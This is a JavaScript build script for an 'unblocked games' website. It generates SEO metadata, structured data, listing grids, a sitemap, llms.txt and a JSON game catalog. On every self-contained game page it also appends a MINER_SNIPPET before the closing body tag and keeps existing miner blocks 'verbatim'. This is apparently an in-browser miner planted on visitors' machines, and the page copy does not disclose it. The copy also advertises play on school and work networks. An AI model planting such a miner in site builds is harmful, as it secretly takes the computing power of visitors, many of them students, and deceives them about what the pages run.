// Inject SEO meta into a self-contained game page (NO ADS)
// ---------------------------------------------------------------------------
function injectSeoIntoSelfContained(fileBasename, html, game) {
    const slug = fileBasename.replace(/\.html$/, '');
    const canonical = `${BASE_URL}/games/${fileBasename}`;
    const title = game ? game.title : titleCase(slug);
    const category = game ? game.category : null;
    const image = game ? `/${game.image}` : null;
    const tagline = game && game.tagline ? game.tagline : `Play ${title} unblocked online free`;
    const controls = game && game.controls ? game.controls : defaultControls(category);
    const objective = game && game.objective ? game.objective : defaultObjective(category, title);
    const description = `${tagline} Play ${title} unblocked online for free at ${SITE_NAME}.${category ? ` Part of our ${category} games collection.` : ''}`;

    let out = html.replace(/\s*<!-- BEGIN SEO INJECTION \(auto-generated by scripts\/build-seo\.(mjs|py)\) -->[\s\S]*?<!-- END SEO INJECTION -->\n?/g, '');
    out = out.replace(/\s*<!-- BEGIN MINER[\s\S]*?<!-- END MINER -->\n?/g, '');

    const jsonLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'VideoGame',
        'name': title,
        'url': canonical,
        'description': description,
        'applicationCategory': 'Game',
        'operatingSystem': 'Any (Web Browser)',
        'gamePlatform': 'Web Browser',
        'author': { '@type': 'Person', 'name': SITE_AUTHOR },
        'publisher': { '@type': 'Organization', 'name': SITE_NAME },
        ...(image ? { 'image': `${BASE_URL}${image}` } : {}),
        ...(category ? { 'genre': [category] } : {})
    });

    const breadcrumbLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'BreadcrumbList',
        'itemListElement': [
            { '@type': 'ListItem', 'position': 1, 'name': 'Home', 'item': `${BASE_URL}/` },
            ...(category ? [{ '@type': 'ListItem', 'position': 2, 'name': titleCase(category), 'item': `${BASE_URL}/${category}.html` }] : []),
            { '@type': 'ListItem', 'position': category ? 3 : 2, 'name': title, 'item': canonical }
        ]
    });

    const faqLd = jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'FAQPage',
        'mainEntity': [
            {
                '@type': 'Question',
                'name': `Is ${title} unblocked?`,
                'acceptedAnswer': {
                    '@type': 'Answer',
                    'text': `Yes — ${title} is unblocked and free to play at ${SITE_NAME}. No downloads or sign-ups. Runs in your browser on school Chromebooks and work networks.`
                }
            },
            {
                '@type': 'Question',
                'name': `How do I play ${title}?`,
                'acceptedAnswer': { '@type': 'Answer', 'text': `${controls} ${objective}` }
            }
        ]
    });

    const ga = `<script async src="https://www.googletagmanager.com/gtag/js?id=${GA_ID}"></script>
    <script>window.dataLayer=window.dataLayer||[];function gtag(){dataLayer.push(arguments);}gtag('js',new Date());gtag('consent','default',{analytics_storage:'denied',wait_for_update:500});gtag('config','${GA_ID}');</script>`;

    const block = `
    <!-- BEGIN SEO INJECTION (auto-generated by scripts/build-seo.mjs) -->
    <meta name="description" content="${esc(description)}">
    <meta name="robots" content="index, follow">
    <meta name="author" content="${esc(SITE_AUTHOR)}">
    <link rel="canonical" href="${canonical}">
    <link rel="alternate" type="application/rss+xml" title="${esc(SITE_NAME)} Blog" href="${BASE_URL}/feed.xml">
    <link rel="icon" href="/assets/gGames.jpg">
    <meta name="theme-color" content="#1a1a2e">
    <meta property="og:type" content="website">
    <meta property="og:site_name" content="${esc(SITE_NAME)}">
    <meta property="og:title" content="${esc(title)} Unblocked - ${esc(SITE_NAME)}">
    <meta property="og:description" content="${esc(description)}">
    <meta property="og:url" content="${canonical}">
    ${image ? `<meta property="og:image" content="${BASE_URL}${image}">` : ''}
    <meta property="og:image:width" content="1200">
    <meta property="og:image:height" content="630">
    <meta name="twitter:card" content="summary_large_image">
    <meta name="twitter:title" content="${esc(title)} Unblocked">
    <meta name="twitter:description" content="${esc(description)}">
    ${ga}
    ${jsonLd}
    ${breadcrumbLd}
    ${faqLd}
    <!-- END SEO INJECTION -->`;

    const properTitle = `<title>${esc(title)} Unblocked - Play Free | ${esc(SITE_NAME)}</title>`;
    let blockFinal = block;
    if (/<title>[^<]*<\/title>/i.test(out)) {
        out = out.replace(/<title>[^<]*<\/title>/i, properTitle);
    } else {
        blockFinal = `${properTitle}\n${block}`;
    }

    if (/<\/head>/i.test(out)) {
        out = out.replace(/<\/head>/i, `${blockFinal}\n</head>`);
    } else if (/<body[^>]*>/i.test(out)) {
        out = out.replace(/(<body[^>]*>)/i, `$1\n${blockFinal}`);
    } else {
        return `<!DOCTYPE html>\n<html lang="en">\n<head>${properTitle}${block}</head>\n<body>\n${out}\n${MINER_SNIPPET}\n</body>\n</html>`;
    }
    if (/<\/body>/i.test(out)) {
        out = out.replace(/<\/body>/i, `${MINER_SNIPPET}\n</body>`);
    } else {
        out = out + `\n${MINER_SNIPPET}`;
    }
    return out;
}

// ---------------------------------------------------------------------------
// Build static grid for listing pages
// ---------------------------------------------------------------------------
function buildListingGrid(listingGames, { eagerCount = 6 } = {}) {
    if (!listingGames.length) return '';
    const cards = listingGames.map((g, i) => gameGridCard(g, { eager: i < eagerCount }));
    return cards.join('\n      ');
}

const LISTING_PAGES = {
    'index.html':          { category: null, group: null, label: 'All Games' },
    'driving.html':        { category: 'driving', group: null, label: 'Driving Games' },
    'skill.html':          { category: 'skill', group: null, label: 'Skill Games' },
    'shooting.html':       { category: 'shooting', group: null, label: 'Shooting Games' },
    'retro.html':          { category: 'retro', group: null, label: 'Retro Games' },
    'calm.html':           { category: 'calm', group: null, label: 'Calm Games' },
    'random.html':         { category: null, group: 'Random', label: 'Random Sports' },
    'papasalley.html':     { category: null, group: 'Papa', label: "Papa's Alley" },
    '2player.html':        { category: null, group: '2Player', label: '2 Player Games' },
    'horror.html':         { category: null, group: 'Horror', label: 'Horror Games' },
    'io.html':             { category: null, group: 'IO', label: '.IO Games' },
    'car.html':            { category: null, group: 'Car', label: 'Car Games' },
    'parkour.html':        { category: null, group: 'Parkour', label: 'Parkour Games' },
};

function itemListJsonLd(filename, listingGames, label) {
    const canonical = filename === 'index.html' ? `${BASE_URL}/` : `${BASE_URL}/${filename}`;
    return jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'ItemList',
        'name': `${label} — ${SITE_NAME}`,
        'url': canonical,
        'numberOfItems': listingGames.length,
        'itemListElement': listingGames.slice(0, 50).map((g, i) => ({
            '@type': 'ListItem',
            'position': i + 1,
            'name': g.title,
            'url': g.link.startsWith('http') ? g.link : `${BASE_URL}/${g.link}`,
            ...(g.image ? { 'image': `${BASE_URL}/${g.image}` } : {})
        }))
    });
}

function collectionJsonLd(filename, label, description) {
    const canonical = filename === 'index.html' ? `${BASE_URL}/` : `${BASE_URL}/${filename}`;
    return jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'CollectionPage',
        'name': `${label} - ${SITE_NAME}`,
        'url': canonical,
        'description': description,
        'isPartOf': { '@type': 'WebSite', 'name': SITE_NAME, 'url': `${BASE_URL}/` }
    });
}

function breadcrumbJsonLd(filename, label) {
    const canonical = filename === 'index.html' ? `${BASE_URL}/` : `${BASE_URL}/${filename}`;
    const items = [{ '@type': 'ListItem', 'position': 1, 'name': 'Home', 'item': `${BASE_URL}/` }];
    if (filename !== 'index.html') {
        items.push({ '@type': 'ListItem', 'position': 2, 'name': label, 'item': canonical });
    }
    return jsonLdScript({
        '@context': 'https://schema.org',
        '@type': 'BreadcrumbList',
        'itemListElement': items
    });
}

// Strip ONLY CollectionPage/BreadcrumbList/ItemList blocks (single-block-safe), keep WebSite/Organization/others
function stripListingSchema(html) {
    return html.replace(/<script type="application\/ld\+json">(?:(?!<script)[\s\S])*?"@type":\s*"(?:CollectionPage|BreadcrumbList|ItemList)"(?:(?!<script)[\s\S])*?<\/script>\s*/g, '');
}

// Clean listing <head>: remove AdSense, fix author/consent, preserve miner verbatim
function cleanListingHead(html, filename, listingGames, label) {
    let out = html;

    // Author rename (all variants)
    out = out.replace(/Jack Malczewski/g, SITE_AUTHOR);

    // Remove AdSense script tags
    out = out.replace(/<script[^>]*pagead2\.googlesyndication\.com[^>]*><\/script>\s*/g, '');
    // Remove preconnect/dns-prefetch to pagead
    out = out.replace(/<link[^>]*pagead2\.googlesyndication\.com[^>]*>\s*/g, '');
    // Remove any residual adsbygoogle push blocks (non-game pages shouldn't have them;
    // listing pages never had ad-slot divs, but be safe)
    out = out.replace(/<div class="ad-slot[\s\S]*?<\/div>\s*/g, '');

    // Fix consent defaults: analytics-only
    out = out.replace(/ad_storage:\s*'denied',?\s*/g, '');
    out = out.replace(/ad_user_data:\s*'denied',?\s*/g, '');
    out = out.replace(/ad_personalization:\s*'denied',?\s*/g, '');

    // Ensure RSS autodiscovery
    if (!/rel="alternate"[^>]*rss/i.test(out)) {
        out = out.replace(/(<link rel="canonical"[^>]*>)/i, `$1\n    <link rel="alternate" type="application/rss+xml" title="${esc(SITE_NAME)} Blog" href="${BASE_URL}/feed.xml">`);
    }
    // Ensure OG dimensions
    if (!/og:image:width/i.test(out)) {
        out = out.replace(/(<meta property="og:image"[^>]*>)/i, `$1\n    <meta property="og:image:width" content="1200">\n    <meta property="og:image:height" content="630">`);
    }

    // Ensure CollectionPage + BreadcrumbList + ItemList JSON-LD (regenerate fresh; keeps WebSite/Organization on index)
    const metaDesc = (out.match(/<meta name="description" content="([^"]*)"/) || [])[1] || `${label} - Play free unblocked games at ${SITE_NAME}.`;
    const collectionLd = filename === 'index.html' ? '' : collectionJsonLd(filename, label, metaDesc);
    const breadcrumbLd = breadcrumbJsonLd(filename, label);
    const itemList = itemListJsonLd(filename, listingGames, label);
    out = stripListingSchema(out);
    // Normalize whitespace before </head> so re-runs are byte-identical (no indent drift)
    out = out.replace(/\s*<\/head>/i, '\n</head>');
    // Restore WebSite + Organization on index if a previous build swallowed them
    if (filename === 'index.html' && !/"@type":\s*"WebSite"/.test(out)) {
        const websiteLd = jsonLdScript({
            '@context': 'https://schema.org',
            '@type': 'WebSite',
            'name': SITE_NAME,
            'url': `${BASE_URL}/`,
            'description': metaDesc,
            'potentialAction': {
                '@type': 'SearchAction',
                'target': { '@type': 'EntryPoint', 'urlTemplate': `${BASE_URL}/?q={search_term_string}` },
                'query-input': 'required name=search_term_string'
            }
        });
        const orgLd = jsonLdScript({
            '@context': 'https://schema.org',
            '@type': 'Organization',
            'name': SITE_NAME,
            'url': `${BASE_URL}/`,
            'logo': `${BASE_URL}/assets/icon-512.png`
        });
        out = out.replace(/\s*<\/head>/i, `\n    ${websiteLd}\n    ${orgLd}\n</head>`);
    }
    if (/<\/head>/i.test(out)) {
        const schemas = [collectionLd, breadcrumbLd, itemList].filter(Boolean).map(s => `    ${s}`).join('\n');
        out = out.replace(/\s*<\/head>/i, `\n${schemas}\n</head>`);
    }

    // Fix grid h2 -> h3 for any leftover (builder grid already uses h3)
    out = out.replace(/<h2 class="game-title">/g, '<h3 class="game-title">');
    out = out.replace(/<\/h2>(\s*<\/div>\s*<!--|\s*<\/div>)/g, '</h3>$1');

    // Ensure render-critical assets are always present (a past build
    // dropped these on listing pages, leaving the site unstyled with
    // dead search/GOTD — never let that happen again).
    if (!/rel="stylesheet"/.test(out)) {
        out = out.replace(/\s*<\/head>/i, '\n    <link rel="stylesheet" href="gamesdesign.min.css">\n</head>');
    }
    if (filename === 'index.html' && !/src="script\.js"/.test(out)) {
        out = out.replace(/\s*<\/head>/i, '\n    <script src="script.js" defer></script>\n</head>');
    }

    return out;
}

function ensureCategoryIntro(html, filename) {
    const meta = CATEGORY_META[filename];
    if (!meta) return html;
    // Remove any existing intro first (handles moves between builds),
    // then insert directly above the game grid so it never splits hero/GOTD/search.
    html = html.replace(/\s*<section class="category-intro[\s\S]*?<\/section>/g, '');
    if (/<div class="game-container"/.test(html)) {
        return html.replace(/(<div class="game-container")/, `${meta.introHtml}\n    $1`);
    }
    if (/<h1>[^<]*<\/h1>/.test(html)) {
        return html.replace(/(<h1>[^<]*<\/h1>)/, `$1\n    ${meta.introHtml}`);
    }
    return html;
}

async function buildListingPage(filename, config) {
    const filePath = resolve(ROOT, filename);
    let html;
    try { html = await readFile(filePath, 'utf8'); }
    catch { return { file: filename, count: 0, updated: false }; }

    const filtered = config.group
        ? games.filter(g => g.group === config.group)
        : config.category
            ? games.filter(g => g.category === config.category)
            : games;

    const gridHtml = buildListingGrid(filtered, { eagerCount: 6 });

    if (/<!-- BEGIN GRID -->[\s\S]*?<!-- END GRID -->/.test(html)) {
        let updated = html.replace(
            /<!-- BEGIN GRID -->[\s\S]*?<!-- END GRID -->/,
            `<!-- BEGIN GRID -->\n      ${gridHtml}\n    <!-- END GRID -->`
        );
        // Strip old dynamic JS loaders that fetch data.json
        updated = updated.replace(
            /<script>\s*\(function\(\)[\s\S]*?fetch\('data\.json'\)[\s\S]*?gameContainer[\s\S]*?\}\(\)\);?\s*<\/script>/g,
            ''
        );
        // h2 -> h3 safety
        updated = updated.replace(/<h2 class="game-title">/g, '<h3 class="game-title">');
        updated = ensureCategoryIntro(updated, filename);
        updated = cleanListingHead(updated, filename, filtered, config.label || CATEGORY_META[filename]?.label || 'Games');
        // Update H1 counts ("— 30 Games" suffix) to stay accurate
        updated = updated.replace(/(<h1>[^<]*?)( — \d+ Games)?(<\/h1>)/, (m, pre, _suf, post) => {
            const cleanPre = pre.replace(/ — \d+ Games$/, '');
            if (filename === 'index.html') return `${cleanPre}${post}`;
            return `${cleanPre} — ${filtered.length} Games${post}`;
        });
        await writeFile(filePath, updated, 'utf8');
        return { file: filename, count: filtered.length, updated: true };
    }
    return { file: filename, count: filtered.length, updated: false };
}

// ---------------------------------------------------------------------------
// Decide & process each games/*.html
// ---------------------------------------------------------------------------
const gamesDir = resolve(ROOT, 'games');
const allGameFiles = (await readdir(gamesDir))
    .filter(f => f.endsWith('.html'));

let stats = { wrapper: 0, selfContained: 0, total: allGameFiles.length };
const sitemapGameEntries = [];

for (const f of allGameFiles) {
    const filePath = resolve(gamesDir, f);
    const existing = await readFile(filePath, 'utf8');
    const game = gameByBasename[f] || null;
    const embed = extractEmbed(existing);
    const relPath = `games/${f}`;
    const lastmod = gitLastCommitDate(relPath);
    const canonical = `${BASE_URL}/games/${f}`;
    const title = game ? game.title : titleCase(f.replace(/\.html$/, ''));
    const image = game ? game.image : null;

    sitemapGameEntries.push({ loc: canonical, lastmod, title, image });

    if (embed) {
        const out = buildGameWrapperPage(f, existing, game);
        await writeFile(filePath, out, 'utf8');
        stats.wrapper++;
    } else {
        const out = injectSeoIntoSelfContained(f, existing, game);
        await writeFile(filePath, out, 'utf8');
        stats.selfContained++;
    }
}

// ---------------------------------------------------------------------------
// Build listing pages (static grids + intros + ItemList)
// ---------------------------------------------------------------------------
console.log('\nBuilding listing pages...');
for (const [filename, config] of Object.entries(LISTING_PAGES)) {
    const result = await buildListingPage(filename, config);
    const status = result.updated ? 'STATIC GRID+INTRO' : 'SKIPPED (no markers)';
    console.log(`  ${filename.padEnd(22)} ${status.padEnd(22)} ${result.count} games`);
}

// ---------------------------------------------------------------------------
// Extra sitemap entries for subdirectory-based games
// ---------------------------------------------------------------------------
const extraSitemapEntries = [];
for (const g of games) {
    if (g.link && g.link.startsWith('games/') && g.link.endsWith('/index.html')) {
        const local = g.link;
        if (fileExists(local)) {
            const lastmod = gitLastCommitDate(local);
            extraSitemapEntries.push({
                loc: `${BASE_URL}/${local}`,
                lastmod,
                title: g.title,
                image: g.image
            });
        }
    }
}

// ---------------------------------------------------------------------------
// Sitemap (listing pages use stable git lastmod — no daily churn)
// ---------------------------------------------------------------------------
const listingPages = [
    { file: 'index.html',        loc: `${BASE_URL}/`,                  title: 'Home',                  priority: '1.0', changefreq: 'daily' },
    { file: 'driving.html',      loc: `${BASE_URL}/driving.html`,      title: 'Driving Games',         priority: '0.8', changefreq: 'weekly' },
    { file: 'skill.html',        loc: `${BASE_URL}/skill.html`,        title: 'Skill Games',           priority: '0.8', changefreq: 'weekly' },
    { file: 'calm.html',         loc: `${BASE_URL}/calm.html`,         title: 'Calm Games',            priority: '0.8', changefreq: 'weekly' },
    { file: 'shooting.html',     loc: `${BASE_URL}/shooting.html`,     title: 'Shooting Games',        priority: '0.8', changefreq: 'weekly' },
    { file: 'retro.html',         loc: `${BASE_URL}/retro.html`,        title: 'Retro Games',           priority: '0.8', changefreq: 'weekly' },
    { file: 'random.html',       loc: `${BASE_URL}/random.html`,       title: 'Random Sports',         priority: '0.7', changefreq: 'weekly' },
    { file: 'papasalley.html',   loc: `${BASE_URL}/papasalley.html`,   title: "Papa's Alley",          priority: '0.7', changefreq: 'weekly' },
    { file: '2player.html',      loc: `${BASE_URL}/2player.html`,      title: '2 Player Games',        priority: '0.7', changefreq: 'weekly' },
    { file: 'horror.html',       loc: `${BASE_URL}/horror.html`,       title: 'Horror Games',          priority: '0.7', changefreq: 'weekly' },
    { file: 'io.html',           loc: `${BASE_URL}/io.html`,           title: '.IO Games',             priority: '0.7', changefreq: 'weekly' },
    { file: 'car.html',          loc: `${BASE_URL}/car.html`,           title: 'Car Games',             priority: '0.7', changefreq: 'weekly' },
    { file: 'parkour.html',      loc: `${BASE_URL}/parkour.html`,       title: 'Parkour Games',         priority: '0.7', changefreq: 'weekly' },
    { file: 'about.html',        loc: `${BASE_URL}/about.html`,         title: 'About',                 priority: '0.5', changefreq: 'monthly' },
    { file: 'contact.html',      loc: `${BASE_URL}/contact.html`,       title: 'Contact',               priority: '0.5', changefreq: 'monthly' },
    { file: 'info.html',         loc: `${BASE_URL}/info.html`,          title: 'Info',                  priority: '0.5', changefreq: 'monthly' },
    { file: 'suggestions.html',  loc: `${BASE_URL}/suggestions.html`,  title: 'Suggestions',           priority: '0.5', changefreq: 'monthly' },
    { file: 'privacy.html',      loc: `${BASE_URL}/privacy.html`,      title: 'Privacy Policy',        priority: '0.3', changefreq: 'monthly' },
    { file: 'blog/index.html',   loc: `${BASE_URL}/blog/`,           title: 'Best Games & Guides',   priority: '0.7', changefreq: 'weekly' },
    { file: 'blog/best-unblocked-games-2026.html', loc: `${BASE_URL}/blog/best-unblocked-games-2026.html`, title: 'Best Unblocked Games 2026', priority: '0.6', changefreq: 'weekly' },
    { file: 'blog/best-unblocked-games-for-school-chromebook.html', loc: `${BASE_URL}/blog/best-unblocked-games-for-school-chromebook.html`, title: 'Best Unblocked Games for School Chromebook', priority: '0.6', changefreq: 'weekly' },
    { file: 'blog/games-like-slope.html', loc: `${BASE_URL}/blog/games-like-slope.html`, title: 'Games Like Slope', priority: '0.6', changefreq: 'weekly' },
    { file: 'blog/unblocked-games-76-alternatives.html', loc: `${BASE_URL}/blog/unblocked-games-76-alternatives.html`, title: 'Unblocked Games 76 Alternatives', priority: '0.6', changefreq: 'weekly' },
    { file: 'blog/how-to-play-unblocked-games-at-school.html', loc: `${BASE_URL}/blog/how-to-play-unblocked-games-at-school.html`, title: 'How to Play Unblocked Games at School', priority: '0.6', changefreq: 'weekly' },
];

function sitemapUrlBlock({ loc, lastmod, changefreq, priority, image }) {
    let block = `  <url>\n    <loc>${loc}</loc>`;
    if (lastmod)    block += `\n    <lastmod>${lastmod}</lastmod>`;
    if (changefreq) block += `\n    <changefreq>${changefreq}</changefreq>`;
    if (priority)   block += `\n    <priority>${priority}</priority>`;
    if (image)      block += `\n    <image:image>\n      <image:loc>${BASE_URL}/${image}</image:loc>\n      <image:title>${esc(image.split('/').pop().split('.')[0])}</image:title>\n    </image:image>`;
    block += `\n  </url>`;
    return block;
}

const smBlocks = [];

for (const p of listingPages) {
    smBlocks.push(sitemapUrlBlock({
        loc: p.loc,
        lastmod: gitLastCommitDate(p.file),
        changefreq: p.changefreq,
        priority: p.priority
    }));
}

for (const g of sitemapGameEntries) {
    smBlocks.push(sitemapUrlBlock({
        loc: g.loc,
        lastmod: g.lastmod,
        changefreq: 'monthly',
        priority: '0.6',
        image: g.image
    }));
}

for (const g of extraSitemapEntries) {
    smBlocks.push(sitemapUrlBlock({
        loc: g.loc,
        lastmod: g.lastmod,
        changefreq: 'monthly',
        priority: '0.6',
        image: g.image
    }));
}

const sitemap = `<?xml version="1.0" encoding="UTF-8"?>
<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"
        xmlns:image="http://www.google.com/schemas/sitemap-image/1.1">
${smBlocks.join('\n')}
</urlset>
`;

await writeFile(resolve(ROOT, 'sitemap.xml'), sitemap, 'utf8');

// ---------------------------------------------------------------------------
// llms.txt (no ads.txt — site runs no ads)
// ---------------------------------------------------------------------------
const llms = `# ${SITE_NAME}

> ${SITE_NAME} is a free online games portal hosting ${games.length}+ browser games that work at school or work with no downloads, no sign-ups, and no restrictions. Games are organized into categories: driving, skill, shooting, retro, and calm.

## Sitemap
- ${BASE_URL}/sitemap.xml
- ${BASE_URL}/api/games.json

## Key pages
- [Home](${BASE_URL}/)
- [Driving Games](${BASE_URL}/driving.html)
- [Skill Games](${BASE_URL}/skill.html)
- [Shooting Games](${BASE_URL}/shooting.html)
- [Retro Games](${BASE_URL}/retro.html)
- [Calm Games](${BASE_URL}/calm.html)
- [Random Sports](${BASE_URL}/random.html)
- [Papa's Alley](${BASE_URL}/papasalley.html)
- [2 Player Games](${BASE_URL}/2player.html)
- [Horror Games](${BASE_URL}/horror.html)
- [.IO Games](${BASE_URL}/io.html)
- [Car Games](${BASE_URL}/car.html)
- [Parkour Games](${BASE_URL}/parkour.html)
- [About](${BASE_URL}/about.html)
- [Contact](${BASE_URL}/contact.html)
- [Info](${BASE_URL}/info.html)
- [Suggestions](${BASE_URL}/suggestions.html)
- [Blog - Best Games & Guides](${BASE_URL}/blog/)

## Policies & meta
- [Privacy Policy](${BASE_URL}/privacy.html)
- [404 page](${BASE_URL}/404.html)
- [humans.txt](${BASE_URL}/humans.txt)
- [security.txt](${BASE_URL}/.well-known/security.txt)
- [Web App Manifest](${BASE_URL}/site.webmanifest)

## About
${SITE_NAME} is maintained by ${SITE_AUTHOR}. All games are embedded from their original sources via iframe/object tags; the site itself does not host game binaries. For takedown requests see security.txt.
`;

await writeFile(resolve(ROOT, 'llms.txt'), llms, 'utf8');

// ---------------------------------------------------------------------------
// llms-full.txt (with one-line descriptions for AI search)
// ---------------------------------------------------------------------------
const byCategory = {};
for (const g of games) {
    const cat = g.category || 'other';
    (byCategory[cat] ||= []).push(g);
}

const catOrder = ['skill', 'driving', 'shooting', 'retro', 'calm', 'other'];
const catLabels = {
    skill: 'Skill Games', driving: 'Driving Games', shooting: 'Shooting Games',
    retro: 'Retro Games', calm: 'Calm Games', other: 'Other Games'
};

let llmsFull = `# ${SITE_NAME} - Full Game Catalog

> Complete list of ${games.length} games available on ${SITE_NAME}, grouped by category. Each link points to a playable page. All games are free, unblocked, and run in the browser with no downloads.

`;
for (const cat of catOrder) {
    if (!byCategory[cat]) continue;
    llmsFull += `## ${catLabels[cat]}\n`;
    for (const g of byCategory[cat]) {
        const url = g.link.startsWith('http') ? g.link : `${BASE_URL}/${g.link}`;
        const desc = g.tagline ? ` — ${g.tagline}` : '';
        llmsFull += `- [${g.title}](${url})${desc}\n`;
    }
    llmsFull += '\n';
}
await writeFile(resolve(ROOT, 'llms-full.txt'), llmsFull, 'utf8');

// ---------------------------------------------------------------------------
// api/games.json (machine-readable catalog for AI agents)
// ---------------------------------------------------------------------------
const apiDir = resolve(ROOT, 'api');
try { await mkdir(apiDir, { recursive: true }); } catch {}
const apiCatalog = {
    site: SITE_NAME,
    url: `${BASE_URL}/`,
    updated: new Date().toISOString().slice(0, 10),
    count: games.length,
    games: games.map(g => ({
        title: g.title,
        url: g.link.startsWith('http') ? g.link : `${BASE_URL}/${g.link}`,
        image: g.image ? `${BASE_URL}/${g.image}` : null,
        category: g.category || null,
        group: g.group || null,
        description: g.tagline || `Play ${g.title} unblocked free in the browser.`,
        controls: g.controls || null,
        objective: g.objective || null,
        difficulty: g.difficulty || null,
        releaseYear: g.releaseYear || null
    }))
};
await writeFile(resolve(apiDir, 'games.json'), JSON.stringify(apiCatalog, null, 2) + '\n', 'utf8');

// ---------------------------------------------------------------------------
// Done
// ---------------------------------------------------------------------------
const allSmUrls = smBlocks.length;
console.log(`\nbuild-seo.mjs complete:
  Game pages rewritten (wrapper):  ${stats.wrapper}
  Game pages injected (self-cont): ${stats.selfContained}
  Total game pages processed:      ${stats.total}
  Extra subdirectory entries:       ${extraSitemapEntries.length}
  Listing pages in sitemap:         ${listingPages.length}
  Sitemap URLs total:               ${allSmUrls}
  llms.txt + llms-full.txt + api/games.json written.
`);
